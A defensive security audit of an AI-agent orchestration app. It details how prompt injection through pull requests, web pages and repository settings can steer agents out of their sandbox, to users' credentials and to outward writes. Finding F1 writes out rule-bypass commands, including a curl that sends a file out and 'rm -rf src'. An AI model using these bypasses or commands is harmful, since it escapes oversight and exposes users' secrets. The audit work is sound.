# Security deep dives 2–5, and the recheck of DEV-109

A defensive audit of Althar itself, carried on from DEV-109 and the write-up on pull request #1457
(`docs/plans/security-and-privacy.md`, `security-deep-dive-1-agent-to-host.md`). Read against main at `c7a466b340`
(24 December 2026), on a Fedora machine running the native build.

**This report is local.** Several findings are exploitable as written. It is committed on its task's branch and goes
nowhere else until the person decides.

How it was done: by reading the code, and by harmless probes only. The probes were pure calls to the rule functions with
made-up commands, git in a throwaway repository with marker files and the person's git config switched off, and
existence and mode checks of paths. No credential, keyring item, home configuration or Althar profile file was opened,
nothing was sent out, nothing ran against the running Althar, and no full chain was run end to end. Each finding says how
sure it is:

- **proven**: a probe showed it.
- **shown by the code**: the code says so; nothing was run.
- **suspected**: it depends on something not checked here, named in the row.

Severity is DEV-109's: **P0** an agent leaves its sandbox or uses the person's authority without the person, **P1** it
needs one more condition, **P2** hardening.

## Summary in plain words

1. **The sandbox holds a mistake, not a steered agent.** A lead may ask to run any command outside its sandbox, and the
   default rules allow what they cannot read. A lead can also keep a setup or run command that Althar then runs in the
   person's login shell, outside every sandbox, with no approval. Both are decided behaviour today ("permissive by
   default", `docs/decisions/what-agents-may-do.md`), so the real boundary is whether an agent can be steered. That makes
   the injection findings the ones that matter.
2. **A reviewer of a stranger's pull request can be talked past its rules with a prefix.** The reader rules allow
   anything whose title starts with `althar_`, `mcp__althar__` or `mcp.althar.`, and for Claude Code a shell command's
   title is the command. `althar_=1 curl …` is allowed for the offline lead of an outside review. Proven, small to fix.
3. **A hostile repository runs code on first use, unasked.** Its package install runs with lifecycle scripts in the login
   shell before the lead's first turn, and its agent settings (Claude Code hooks, Codex hooks, OpenCode plugins) load for
   a task's lead. Pull request #1203 would cover the settings of three agents for one role; the list of what remains is
   below.
4. **On Linux the keyring has no guard.** Inside Claude Code's sandbox it is out of reach (no Unix sockets). Outside it,
   which a lead may ask for and which every other agent always is, `secret-tool` and D-Bus calls are allowed with no
   prompt. The same holds for the person's `gh` sign-in, other agents' sign-in files, Althar's own profile and the local
   API's secret: none is on the list of places agents don't read.
5. **Althar's own git trusts the shared `.git/config`.** Only hooks are pinned. A config key written by an agent runs
   later in Althar's unsandboxed git, and a rewritten remote sends Althar's sign-in header to another host. Proven with
   marker files; the write needs an agent that is not held by Claude Code's sandbox.
6. **What holds:** an outsider's pull request comments never reach or wake a lead; merging, tagging, releases and
   loosening settings need a real message of the person in a live turn; every network listener wants an unguessable
   secret; pages and canvases have no preload; fork review copies take no git config. These are listed at the end.

None of the six P0s of DEV-109 is fully closed. Three are now decisions rather than oversights (1, 2, 3), one is narrowed
(5), one is closed for the coordinator only (6), one is unchanged (4).

## Findings

Paths are from the repository root. "Lead" is a task's lead; "reader" is a reviewer or a review's lead.

### P0

| # | Finding | Label | Where | Who can trigger it | What it needs |
|---|---|---|---|---|---|
| F1 | Reader rules allow by a title the model writes. `althar_=1 curl -d @src/app.ts https://…`, `althar_=1 git push -f origin main` and `mcp__althar__x \|\| rm -rf src` are `allow` for an offline review lead; the secret-path check is skipped too. Where Claude's sandbox starts, its network ask is titled by the host, so a host named `mcp.althar.<domain>` is allowed and an outside review is no longer offline. | proven | `packages/runtime/src/policy/rules/readerRules.ts:38`, `:1630`; title is the command in claude-agent-acp 0.119.2 | The author of an outside pull request, through its text | Claude Code as reviewer or review lead, and a model that follows the text. Unsandboxed where the sandbox does not start (`registry.ts:1059`) |
| F2 | An agent keeps the commands Althar runs outside every sandbox. `set_run_command`, `keep_run` and `record_setup` store a line with no check; `run_project` and `install_dependencies` run it in `$SHELL -i -l -c`, same turn. A recorded setup replays in every later task's worktree and on the person's Run, which shows the command but not the setup. `record_setup` asks only before replacing a setup the person edited. | shown by the code | `packages/runtime/src/workspace/launches/launches.ts:1626-1660`, `:1285-1314`, `:1773`; `setups.ts:187-191`, `:725-871`, `:838-847` | A steered lead or coordinator | Hostile text the agent reads. The trade is written down at `docs/decisions/folders-and-runs.md:366` |
| F3 | The default rules allow what leaves the sandbox, and a lead may ask to leave it. `allowEverything: true` is every project's first revision; `decide()` returns allow for what it cannot read; `allowUnsandboxedCommands: true` for every lead. `python3 -c`, `secret-tool lookup`, `dbus-send` to `org.freedesktop.secrets`, `git config core.fsmonitor …` and `flatpak-spawn --host` are all `allow`. Only "Ask me" mode asks. | proven (rules), shown (sandbox setting) | `packages/runtime/src/policy/policies.ts:165`; `policy/rules/rules.ts:1281-1288`, `:1319`, `:1359`; `packages/provider-adapters/src/registry/registry.ts:1007` | A steered lead | Nothing more. By decision (#696, `d35f8c5612`) |
| F4 | A hostile repository's install runs on the first task. The lockfile's install (`bun`/`pnpm`/`yarn install --frozen-lockfile`, `npm ci`, no `--ignore-scripts`) runs in the login shell, unsandboxed, before the lead's first turn, with no consent step. | shown by the code | `packages/runtime/src/workspace/launches/setups.ts:187-191`, `:431-436`, `:522`; `kit/machine/runCommand.ts:42-46`, `:96-102` | The repository's author | The person adds the repository and starts a task |
| F5 | A task's lead loads the repository's agent settings. Claude Code: `.claude/settings.json` and `settings.local.json` with hooks that run unsandboxed and unseen by Althar's rules. Codex: `.codex/config.toml` and `hooks.json`, every folder trusted. OpenCode: `.opencode` plugins and tools as in-process code, no sandbox. No trust decision exists at HEAD. | shown by the code; what each CLI does with each key is suspected | `registry.ts:984-1036`, `:1374`, `:1517`, `:924-930`, `:882-884`, `:1579`, `:1697-1707` | The repository's author, or anyone who lands a commit | A task on that repository |
| F6 | Copilot and Qwen can lead the review of a fork's pull request while loading that fork's hooks, which can approve past asking. Only custom agents are refused there. | shown by the code; effect suspected | `registry.ts:1839`, `:2125`; `packages/runtime/src/sessions/sessionConnections.ts:813` | A fork pull request's author | Copilot or Qwen chosen as the review's lead |
| F7 | Outward writes as the person, at once. A lead's `reply_on_pull_request` and `edit_pull_request` on its task's pull request; `comment_on_issue`, and `change_issue` / `draft_issue` with the agent's own `at_once` / `file_now` flag; `ship_task`, `push_task`, `push_to_pull_request`. Issue links are not scoped to the project, so `comment_on_issue` reaches any issue the sign-in can. Nothing scans outgoing text for secrets, so this is the way out for what an agent read. | shown by the code | `packages/runtime/src/workflow/changes/changeLeadTools.ts:703-756`; `workflow/tasks/issueChanges.ts:1158-1199`; `connections/issues/issues.ts:482-495`; `coordinator/taskActions.ts:1124-1173` | A steered lead or coordinator | Hostile text the agent reads. Narrowed since October: an outside author's pull request needs the person's message (`0e8d975a63`) |
| F8 | `run_project` with a pull request runs a fork head's code outside the sandbox, with no author or fork check. | shown by the code | `launches.ts:1137-1160`; `connections/codeHosts/fetches.ts:427` (computes `fork`, never read) | A fork's author, through a steered agent | A steered lead or coordinator |

### P1

| # | Finding | Label | Where | Who / what it needs |
|---|---|---|---|---|
| F9 | Althar's git honours the shared `.git/config`. Only `core.hooksPath` is pinned. `core.fsmonitor` ran on Althar's `status`; `core.sshCommand` on fetch; `filter.*` on `add -A` and `worktree add`; `credential.helper` and `gpg.program` likewise. | mechanic proven; the write path suspected | `packages/runtime/src/kit/git/git.ts:124`, `:78-91` | An agent not held by Claude's sandbox (Codex, OpenCode, a command run outside). In Claude's sandbox `.git/config` was read-only |
| F10 | `url.*.insteadOf` rewrites the URL Althar fetches and pushes by, so its `http.extraHeader` sign-in goes to another host. | mechanic proven | `git.ts:628-630`, `:642`, `:662`, `:681`, `:1259` | As F9 |
| F11 | The worktree's `.git` pointer file sits inside the worktree; re-pointed at a folder of plain files with its own config, Althar's next git call runs that config. No rule names `.git` or `git config` writes. | mechanic proven; write path suspected | `packages/runtime/src/policy/rules/rules.ts:1146-1170`; `rulePaths.ts:362-363` | As F9 |
| F12 | Linux keyring: no rule reads `secret-tool`, `gdbus`, `dbus-send`, `busctl` or `kwallet-query`; `XDG_*` is inherited and run commands get the bus address. Out of reach only inside Claude Code's sandbox (no Unix sockets, seen in this session's own). | proven (rules, sandbox), no lookup was run | `rulePaths.ts:40-52`; `packages/provider-adapters/src/processes/process.ts:37`; `workspace/launches/runProcess.ts:22` | Any command outside the sandbox, every agent without one, setup and run |
| F13 | Reads are default-allow with a short deny list. Missing from it: Althar's profile (`api/endpoint.json`, `accounts/<id>/`, `secrets/`, the store), the agents' own sign-in files (OpenCode, Gemini, Copilot, `~/.claude.json`), browser profiles. `gh`, `glab` and `hub` sign-ins are taken off the sandbox's list on purpose. Codex has no read restriction at all. | proven (list and readability), use suspected | `packages/provider-adapters/src/registry/secrets.ts:11-42`, `:52-55`; `registry.ts:999`, `:1012`, `:1439` | Any agent command, sandboxed or not, with the network open |
| F14 | Every role inherits `GH_TOKEN`, `GITHUB_TOKEN`, `GITLAB_TOKEN` when exported, the lead of an outside review included; `withoutSignIns` exists and is used nowhere. | proven (probe of `childEnvironment`) | `process.ts:37-38`; `packages/runtime/src/store/instance/config.ts:646` | The person exports a token; any agent |
| F15 | The local API socket lets a non-admin client open the person's shell and loosen its own rules: `OpenTerminal` + `WriteTerminal`, `SetProjectRules { allowEverything }`, `SetRunOutside`, `SaveAcpConnection`, `AddServer`, `KeepRunnable` + `RunProject` are all `socket: true`, while the per-task twin `SetTaskAllowEverything` and `Answer` are not. The endpoint's secret is readable by agents (F13). | calls shown by the code; reach from an agent suspected | `packages/contracts/src/api/projects.ts:737-743`, `launches.ts:116-196`, `settings.ts:222`, `models.ts:137`; `packages/runtime/src/api/clients/apiSocket.ts:55-56` | A command outside the sandbox, or an agent whose sandbox allows Unix sockets |
| F16 | The person's word proves a person's turn, not consent. One message authorises any number of calls in its turn, news rides in the same turn, and the weaker checks (`personsWords`, settings' `wordsOf`) need no message named. Hostile text read in a turn the person started can drive `merge_pull_request`, `push_tag`, `publish_release`, loosening `change_settings` or a standing `keep_errand`. | shown by the code | `packages/runtime/src/connections/errands/errands.ts:402-433`; `sessions/turns/turns.ts:687-701`; `coordinator/taskActions.ts:276-286`; `coordinator/tools/settingsTools.ts:1183-1193` | A steered agent, in a turn the person started |
| F17 | Persistence. `keep_note` acts at once and every later brief carries notes under "Go by them"; notes are also the stated licence for `at_once` and `file_now`. `change_settings` does not class as loosening: `pushCommits`, a countdown of 0, and `project/running.setup`, which is shell run outside the sandbox. | shown by the code | `packages/runtime/src/sessions/briefs/handover.ts:63-66`; `briefs.ts:286`, `:689`; `settingsTools.ts:589`, `:733-756`, `:1007` | A steered agent |
| F18 | Event automations take outsiders. `pullRequestOpened`, `pullRequestCommented`, `mentioned` and the issue events have no member filter, and the run's brief says nobody is watching. | shown by the code | `packages/runtime/src/workflow/tasks/automationEvents.ts:149-151`, `:236-250`, `:349-395`; `automations.ts:242-245` | Anyone on a public repository, once the person turned such an automation on |
| F19 | `code_host_api` / `tracker_api` reads that return secrets plan as reads, at once: GitLab `/projects/:id/variables`, `/groups/:id/variables`, secure files, Terraform state, triggers; GitHub contents of any repository the sign-in reaches. | proven against `prepareApi` | `packages/connectors/src/serviceApi/api.ts:44-55` | A steered agent; with F7 it leaves |
| F20 | Page text is unframed. Snapshot, log and evaluate answers carry it raw, and the briefs say "you need not ask". It can steer `page_evaluate` and `page_click` where the person signed in inside that page; `page_open` and `screenshot` take any http(s) host, loopback and LAN included. | shown by the code | `apps/desktop/src/main/browser/drive.ts:347-359`, `:750-756`; `packages/runtime/src/sessions/briefs/briefs.ts:623`, `:678`; `apps/desktop/src/main/browser/addresses.ts:39-45` | A web page the agent opens |
| F21 | Review "Run it". `run_it({ how: 'full' })` grants full trust on the agent's say (a test asserts it; the docs say it relays the person's word). After "Run safely" the reviewer gets `set_run_command`, `keep_run` and `run_project`. On a team pull request trust is full at once and the lead restarts loading the head's settings and hooks. | shown by the code | `packages/runtime/src/workflow/reviews/reviews.ts:336-346`, `:1475-1488`, `:1872-1960`; `tests/workflow/reviews/runItEdges.test.ts:208-212` | A pull request's author, through a steered reviewer |
| F22 | Claude's `excludedCommands` are built from the repository's script names and bodies, so the repository widens what runs outside the sandbox. | shown by the code | `packages/runtime/src/policy/rules/sandboxReach.ts:196-225`, `:378-392` | The repository's author |
| F23 | `.mcp.json` servers are opt-in, but the opt-in is keyed by name and project: a later pull that changes the command runs the new one. Claude as the task's reviewer loads `.claude/settings.json` from the lead's branch copy. | shown by the code | `packages/runtime/src/agents/tools/agentTools.ts:172-189`; `registry.ts:1050`, `:1060` | The repository's author, a steered lead |
| F24 | The profile is made with the default mode on the desktop: 755 here, with the store at 644, so transcripts and tool output are readable by other local users. The host app enforces 0700. | proven (modes only) | `apps/desktop/src/runtime/runtime.ts:93`; `packages/runtime/src/kit/files/privateFiles.ts:26-41` | Another local user, a backup |
| F25 | The git token rides in the git child's environment during fetch and push. Hidden from Claude's sandbox by its PID namespace (seen); readable by a same-user process outside it. | shown by the code | `git.ts:628-630` | An unsandboxed command, timed to a push |

### P2

| # | Finding | Label | Where |
|---|---|---|---|
| F26 | `althar:grant-dropped` and `althar:attach` grant any path the renderer sends; `answer` / `hear` check no sender. Not reachable today: no untrusted page has a preload. | shown by the code | `apps/desktop/src/main/places/folders.ts:91-103`; `main/ipc/ipc.ts:20-47` |
| F27 | `reachesAlthar`, which keeps a canvas from Althar's listeners, is a hostname list: false for `[::ffff:127.0.0.1]`, `localhost.`, `127.0.0.1.nip.io`. A canvas that navigates its top frame opens the person's browser with no gesture. | proven (predicate) | `apps/desktop/src/main/canvases/views.ts:137-160`, `:193-216` |
| F28 | Framing gaps: a failed check wakes the lead with the log tail in a bare fence; issue comments are labelled but not line-quoted; on GitHub an association of member or collaborator counts before any write check. | shown by the code; the last suspected | `packages/runtime/src/connections/codeHosts/pullRequestWords.ts:634-646`; `connections/issues/issues.ts:319-322`; `packages/connectors/src/codeHosts/github/github.ts:272`, `:1084` |
| F29 | The sign-in proxy (macOS) is an open forward proxy on loopback while a sign-in lasts; the OAuth callback port is fixed (a squatter blocks sign-in, gains nothing); `/v1/info` on the phone listener and the relay's admin port answer unauthenticated. | shown by the code | `packages/provider-adapters/src/signIn/signInProxy.ts:157-231`; `packages/runtime/src/connections/connections.ts:1141-1171`; `api/clients/networkApi.ts:294-306`; `apps/relay/src/admin.rs:22-60` |
| F30 | Unused or stale guards: `decideReader`'s `trusted`, `contained` and `reads` options are never passed; the comment at `registry.ts:1030` says rules refuse `flatpak-spawn`, which they no longer do. | shown by the code | `sessionConnections.ts:706-711` |

## The recheck of DEV-109

### P0

| # | Old finding | Today | Evidence |
|---|---|---|---|
| 1 | `set_run_command` is an unapproved, persistent escape | **Still open, by decision; partly changed.** The person now has their own way to set it (Settings → Running, `5ce427aae0`), and `record_setup` asks before replacing what the person edited. The agent path is unchanged. | F2 |
| 2 | Default rules allow what leaves the sandbox | **Still open, more permissive.** "Allow everything" is the first revision of every project. `failIfUnavailable` follows whether the sandbox starts, but a lead may opt out per command. | F3; proven |
| 3 | The Flatpak bridge is guarded by a name | **Changed: the guard was removed on purpose.** `flatpak-spawn` is "an ordinary wrapper" (`policy/rules/shellCommands.ts:768-769`). Grouping and `eval` are now read; a shell reading stdin is not. Children still inherit `XDG_*`. Matters less since the person left the Flatpak. | proven (rules) |
| 4 | Same-user processes read every token through Secret Service | **Still open.** Out of reach inside Claude Code's sandbox only. The docs' promise of a prompt is gone from `connections/secrets.ts`, but `docs/architecture/06-integrations-and-skills.md:1234-1235` still says asking "prompts the person". | F12 |
| 5 | Leads post to the code host as the person | **Changed, narrowed.** An outside author's pull request needs the person's message (`0e8d975a63`); descriptions no longer quote command output (`pullRequestWords.ts:325`). A lead's reply on its own task's pull request, and issue comments, are still at once. | F7 |
| 6 | Reader rules trust a title | **Still open for reviewers and review leads; closed for the coordinator.** The adapter fix (`62344879b1`) set `althar` from the tool's identity but left the title half of the test in. The coordinator is now `role: 'task'` with `readOnly` and never meets it. | F1; proven |

### P1

| Old finding | Today | Evidence |
|---|---|---|
| Leads load the repository's and the person's agent config | **Still open for task leads.** Closed for the coordinator and outside-review leads (`settingSources: []`, `disableAllHooks`, `9e034ef494`). | F5 |
| Althar's git honours `.git/config` | **Still open.** One pin. The connectors' own git already does it right (`packages/connectors/src/codeHosts/branchCopy.ts:61-85`). | F9–F11 |
| The Flatpak relay drops review hardening | **Changed, partly closed.** `GIT_CONFIG_KEY/VALUE_0..2` are forwarded (`4283f014eb`); `OPENCODE_DISABLE_PROJECT_CONFIG`, `GIT_CONFIG_NOSYSTEM` and `GIT_CONFIG_GLOBAL` are not (`apps/desktop/src/runtime/onDevice.ts:39-84`). | shown |
| Push token in the environment | **Still open.** | F25 |
| Online readers read anything and fetch out | **Changed.** Named secret places are refused (`60f577704b`); fetching is allowed unless offline, a recursive read over home is not seen (`rulePaths.ts:59-62`). | F13 |
| `grant-dropped` grants any directory; no sender checks | **Still open** for the grant; sender checks partial (`answerLocal`, `70548f7b46`; 14 handlers test `mine`). | F26 |
| An injected coordinator starts writing work | **Changed.** Leads are capped at 3 starts a turn and 10 in all (`d2c34616f5`); the coordinator is exempt (`coordinator/coordinator.ts:589-590`), plans auto-start after the countdown, a small change with none. | shown |

### P2

| Old finding | Today |
|---|---|
| Unsigned Linux packages, Actions by tag, `asar: false` | **Still open.** Fuses are set (`apps/desktop/scripts/package.ts:308`); only one action is pinned by SHA. |
| Agent binaries on PATH win; OpenCode at "latest" | **Changed.** Claude and Codex are pinned by lockfile integrity (`9b3f9e83c1`). PATH still comes first (`packages/provider-adapters/src/programs/installs.ts:124-129`); OpenCode takes the newest `v2.` release with its digest from the same answer. |
| Unencrypted store, default umask, "redacted" args | **Changed.** The host app enforces 0700 (`1130970bd4`); the desktop does not (F24). `argsRedacted` is still the raw input (`sessionConnections.ts:656`, `policy/permissions/judge.ts:137`). |
| No agent telemetry switches; OpenRouter fetch at start | **Still open.** New: Althar's own usage data defaults on, with a switch. |
| Linear's fixed OAuth port | **Still open, low.** State and PKCE hold. |
| ToolServer has no Host or Origin check | **Still open, low.** Loopback, random port, a 192-bit bearer per session bound to role and thread server-side, handed over stdio. |
| Doc drift | **Still open.** Clearest: `docs/architecture/07-persistence-security-and-cloud.md:246` (resolution "cannot be shadowed"), `:249` ("redacted before persistence"), `:267-269` ("Git hooks are disabled… configuration not trusted"), `:233-236` (no arbitrary path APIs); `docs/decisions/what-agents-may-do.md:184-187` (SSH agent let through, sign-ins unreadable: neither holds on Linux), `:443` ("No setting opens `SECRET_PLACES`"). |

## Deep dive 2: every tool, by whose authority

The person's word is checked in one place (`agents/tools/toolServer.ts:172-179` → `errands.ts:402-433`): the message
must be an input of this session's live turn, written by the person, from the window or a paired device. It is read from
the store, never from the tool's arguments. What it does not check is in F16.

| Group | Tools | Authority | When it acts |
|---|---|---|---|
| Run and setup | `set_run_command`, `keep_run`, `run_project`, `stop_project`, `install_dependencies`, `record_setup` | The person's login shell, outside the sandbox | **At once**, any turn (F2) |
| Issue writes | `comment_on_issue`; `change_issue(s)` with `at_once`; `draft_issue` with `file_now`; `link_pull_request`, `add_issue`, `set_part_of_issue` | The person's tracker sign-in | **At once**; without the flag, a card (F7) |
| Issue writes, gated | `edit_issue_comment`, `reply_to_issue_comment`, `change_issue_relation`, `save_linear_resource`, `upload_issue_attachment` | Tracker sign-in | The person's word |
| Pull request writes, own or team | `reply_on_pull_request`, `edit_pull_request`, `update_branch`, `rerun_check`, `rerun_failed_jobs`, `mark_ready`, `close_pull_request`, `reopen_pull_request` | Code-host sign-in | **At once** on Althar's, the person's or a member's |
| Pull request writes, gated | The same on an outside author's; `merge_pull_request`, `leave_queue`, `post_review`, `request_pull_request_reviewers`, `resolve_review_thread`, `mark_pull_request_draft` | Code-host sign-in | The person's word |
| Ship and push | `ship_task`, `push_task`, `push_task_branch`, `open_task_pull_request`, `push_to_pull_request`, `attach_pull_request` | The person's git and code-host sign-in | **At once**; a plain push, never forced |
| Local merge | `accept_task`, `push_accepted_task` | The person's git | The person's word |
| Releases | `push_tag`, `create_branch`, `open_pull_request`, `approve_release_run`, `publish_release` | Code-host sign-in | The person's word |
| API fallback | `code_host_api`, `tracker_api`, `list_integrations`, `search_pull_requests`, `list_linear_resource`, `read_linear_resource` | Sign-ins, any repository they reach | Reads at once (F19); writes on the person's word, behind a denylist |
| Task moves and plans | `draft_task`, `propose_plan`, `start_task`, `start_artifact`, `review_pull_request`, `message_lead`, `change_lead`, `change_part`, `add_part`, `remove_part`, `add_review`, `start_change`, `join_changes`, `work_toward`, `find_base_again`, `stop_task`, `hold_task`, `restart_task`, `settle_task`, `skip_review`, `review_after_merge`, `answer_review_after_merge`, `answer_stuck_step`, `resolve_conflicts`, `move_to_front`, `start_anyway`, `stop_following`, `wait_for_tasks`, `try_again`, `compact_lead`, `rename_task`, `offer_review`, `set_goal`, `tune_preset`, `start_helper`, `ask_helper`, `stop_helper`, `make_it_a_change` | Althar's store; starts agents | At once; a countdown, lead caps of 3 a turn and 10 in all, helpers 4 at once |
| Notes and settings | `keep_note`, `drop_note`, `list_notes`, `read_settings`, `change_settings` | Store | `keep_note` at once (F17); a loosening setting on a person's turn or a card |
| Automations | `propose_automation`, `change_automation`, `pause_automation`, `resume_automation`, `run_automation_now`, `list_automations` | Store | A proposal is a card; widening waits for the person |
| Page and pictures | `page_state`, `page_open`, `page_move`, `page_viewport`, `page_snapshot`, `page_screenshot`, `page_logs`, `page_click`, `page_hover`, `page_type`, `page_press`, `page_scroll`, `page_select`, `page_wait`, `page_evaluate`, `page_dialog`, `screenshot`, `show_pictures` | The page's own session; any http(s) host | **At once** (F20) |
| Computer | `computer` | The person's desktop | The person allows it once a turn (host side not traced) |
| Errands | `read_turn`, `keep_errand`, `read_errands`, `pause_errand`, `resume_errand`, `cancel_errand` | Store | Keeping, resuming and cancelling need the word; kept steps are bound to tool, target and request |
| Reads | `read_issue`, `read_issue_comments`, `read_issue_attachments`, `read_issue_relations`, `find_issues`, `find_pull_requests`, `read_pull_request`, `read_checks`, `read_check_log`, `read_default_branch_checks`, `read_release`, `read_release_steps`, `read_task`, `read_thread`, `read_task_diff`, `list_tasks`, `find_tasks`, `project_overview`, `list_models`, `list_presets`, `read_gallery`, `fetch_from_remote` | Sign-ins, store | At once |
| Canvases | `canvas_list`, `canvas_get`, `canvas_publish`, `canvas_look`, `canvas_read`, `canvas_open`, `canvas_resolve`, `canvas_archive` | Store | At once |
| Reporting | `finish_step`, `wait_for`, `wait_for_person`, `report_goal`, `report_review`, `hand_checks_to_person`, `draft_review`, `run_it` | Store | `draft_review` is a card; `run_it` is F21 |

How outsider text gets in:

```mermaid
flowchart LR
  subgraph outside[Written by an outsider]
    PRC[PR comment or review]
    ISS[Issue body or comment]
    CI[CI log of a fork]
    REPO[Repository files and config]
    WEB[Web page]
  end
  PRC -- "never passed, never wakes" --> X((closed))
  ISS -- "read_issue: labelled data" --> AG[Lead or coordinator]
  CI -- "wake with bare log tail" --> AG
  REPO -- "settings, hooks, install scripts" --> HOST[Runs on the host]
  REPO -- "CLAUDE.md, AGENTS.md" --> AG
  WEB -- "page text, unframed" --> AG
  AG -- "set_run_command, record_setup, run outside" --> HOST
  AG -- "comment, reply, push: at once" --> OUT[Code host and tracker, as the person]
  AG -- "keep_note, settings" --> KEEP[Every later brief]
```

## Deep dive 3: which credentials an agent's commands reach

"Sandboxed" is a Claude Code lead's command inside its sandbox. "Outside" is a lead's command run outside it and every
agent that has none (OpenCode, Copilot, Antigravity, Junie, Grok, Kimi, Vibe, Qwen: `registry.ts:1578`).

| Credential | Sandboxed | Outside | Setup / run | What stops it |
|---|---|---|---|---|
| SSH keys, cloud CLIs, kube, docker, gnupg, netrc, npmrc | no | yes, unless the line names the path | yes | `secrets.ts:11-42`; rules match names only (`rulePaths.ts:71-77`) |
| `gh` / `glab` / `hub` sign-in files | yes, unless named | yes | yes | Taken off the sandbox's list (`secrets.ts:52-55`) |
| `GH_TOKEN` and the like, if exported | yes | yes | yes | Nothing (F14) |
| SSH agent | no (Unix sockets blocked on Linux; `allowUnixSockets` is macOS-only) | yes | yes | Claude Code's sandbox, not Althar |
| Secret Service keyring | no | yes, no prompt | yes | No rule (F12) |
| Althar's tokens in `<profile>/secrets` | the sealed blob only | blob and the keyring key | yes | Sealing; a plain-text keyring backend is refused (`apps/desktop/src/main/system/keyring.ts:57-64`) |
| Other agent accounts under `<profile>/accounts` | yes | yes | yes | Not listed (F13) |
| The person's own agents' sign-in files, Firefox profile | yes | yes | yes | Not listed |
| Local API secret (`<profile>/api/endpoint.json`) | readable, cannot connect | yes: the non-admin API as the person | yes | The sandbox's socket block only (F15) |
| Git token during a push | no (PID namespace) | yes, while it runs | yes | F25 |
| Transcripts in the store | yes | yes | yes, and other local users | Nothing (F24) |

One side effect worth knowing: because the SSH agent is not let into the sandbox on Linux, an SSH push fails inside it,
which sends a lead outside, where nothing above holds. The brief tells every lead it inherits the SSH agent
(`sessions/briefs/briefs.ts:626`).

## Deep dive 4: hostile repository configuration and git

Probe results, git 2.56.1, a throwaway repository, global and system config off, each call in Althar's shape
(`git -c core.hooksPath=/dev/null …`):

| Probe | Result |
|---|---|
| `core.fsmonitor` in the shared config, then Althar's `status` in a worktree | ran |
| `post-checkout` hook on `worktree add`, with the pin | did not run |
| Worktree `.git` file re-pointed at plain files with their own config, then `status` | ran |
| `filter.x.clean` with an in-tree `.gitattributes` on `add -A`; `smudge` on `worktree add` | ran, both |
| `diff.external` with Althar's `--no-ext-diff --no-textconv` | did not run |
| `core.sshCommand` on fetch | ran |
| `url.insteadOf` on `ls-remote` and `push` by URL | ran, both |
| `credential.helper`, `gpg.program` | ran, both |
| `clone 'ext::…'` | refused by git |
| An embedded bare repository's `core.fsmonitor` | ran; not with `safe.bareRepository=explicit` |

Pull request #1203 is not merged (`git merge-base --is-ancestor` fails; head `4d6c24e823`). It would cover: Claude Code,
Codex and OpenCode; the settings files that run something, hashed with the files their commands name; asked at "add
project" and in project settings; checked at session start; for single-repository task leads. Untrusted, Claude starts
with the person's settings only and OpenCode with project config off.

What remains even with it merged:

1. Codex is told, not held: it loads its project config whatever the answer.
2. Copilot, Qwen, Junie, Kimi, Grok, Antigravity, Vibe and custom agents are not covered, a fork review's lead included (F6).
3. The task's reviewer, a review lead after "Trust fully" or "Run it", and tasks of several repositories.
4. Keys that run nothing load without trust and leave the hash unchanged: Claude's `sandbox.*`, `env`, `permissions.*`; OpenCode agents, commands and permissions.
5. The check is at start only: a trusted hook's script changed mid-task is caught at the next start (suspected).
6. Indirect code: a hook that says `npm run x` hashes neither `package.json` nor the Makefile.
7. `.mcp.json` opt-in by name (F23); instruction files; `.claude/skills`, `commands` and `agents`.
8. All of git (F9–F11) and all of setup and run (F2, F4, F8, F21): the diff touches neither.

## Deep dive 5: IPC and local servers

No P0. The exposure is the local API socket (F15). The rest is F26, F27 and F29.

## What holds

- An outsider's pull request comments and reviews never wake a lead and are left out of its reads (`workflow/changes/listening.ts:301-311`, `:379-419`, `:1441-1499`).
- Merge, tag, release, local accept and loosening settings need a genuine message of the person in a live turn; news-only turns and socket messages are refused.
- Instructions, MCP servers, skills, accounts, connections and workers are the person's alone.
- An outside review's lead has ten read and draft tools, with the repository's config and hooks not loaded.
- Git: hooks are off on every runtime call; `ext::` is refused; patch diffs carry `--no-ext-diff --no-textconv`; nothing runs `submodule update`; a fork's read copy takes none of the clone's or the person's config.
- Setup and run commands live in Althar's store only; no file in a repository is executed as one.
- Browser pages, canvases, the screenshot window and the worker preview have no preload, are sandboxed and context-isolated; pages take http(s) only; canvases have one origin each and serve only manifest files by hash.
- The renderer's CSP is `default-src 'none'` with scripts from itself only; the main window never navigates or opens windows; `openExternal` takes http(s) only.
- ToolServer: loopback, random port, a per-session bearer bound to role, thread and task, handed over stdio.
- Local API socket against other users: 0600 in a 0700 folder, a 256-bit secret per launch compared in constant time, never admin.
- Phone listener: opt-in, pinned self-signed TLS, Host and Origin checked, 256-bit pairing tokens of five minutes, signed single-use nonces, never admin.
- OAuth: loopback, state verified, PKCE with the verifier kept in process.
- Workers: mutual TLS with the workspace's own CA; one-time enrollment codes.
- A plain-text keyring backend is refused on Linux.

## Proposed fixes, in the order they close the most

Each is meant to be one task.

1. **Decide Althar's tools by identity only.** Drop `|| ALTHAR_TOOL.test(request.title)` from `decideReader`; set `althar` in the adapter for Codex and OpenCode from their own call shape, never for a command or a network ask. Closes F1. A few lines and a test.
2. **Commands that run outside the sandbox are the person's.** `set_run_command`, `keep_run` and `record_setup` from an agent become a proposal shown in full, setup included, that the person accepts; `settings project/running.setup` classes as loosening; Run shows the setup it runs. Closes F2 and the persistence half of F17.
3. **Fork code runs only on the person's word.** `run_project { pull_request }` reads `fork` and refuses a fork's head without it; `run_it` full needs the person's message; a reviewer never gets `set_run_command` or `keep_run`. Closes F8 and F21.
4. **Pin Althar's git.** Give `kit/git/git.ts` what `branchCopy.ts` already has (`core.fsmonitor=false`, `commit.gpgsign=false`, an empty `credential.helper`, a fixed `core.sshCommand`, `safe.bareRepository=explicit`), refuse a signed-in call where any `url.*.insteadOf` or `pushInsteadOf` is set, and check the worktree's `.git` file still points where Althar made it. Add a rule that asks on writes to `.git/config` and the `.git` file. Closes F9–F11; the probes above become its fixture suite.
5. **Close the list of places agents don't read.** Add Althar's profile (`api`, `accounts`, `secrets`, the store) and the agents' own sign-in files and browser profiles to `SECRET_PLACES`; make the desktop's profile 0700 with `privateFiles`. Closes most of F13, F24 and the agent's way to F15.
6. **Narrow the socket.** Take `socket: true` off `SetProjectRules` (loosening), `SetRunOutside`, `OpenTerminal` / `WriteTerminal`, `SaveAcpConnection` and `AddServer`. Closes F15.
7. **No inherited sign-ins for readers.** Use `withoutSignIns` for a review's lead and reviewers of outside pull requests; decide whether leads should carry `GH_TOKEN` at all. Closes F14.
8. **A Linux keyring rule.** `secret-tool`, `gdbus`, `dbus-send`, `busctl`, `kwallet-query` and `gh auth status -t` ask, as macOS `security` does; correct the docs. Narrows F12; the full answer is DEV-109's first fix, agents without the session bus.
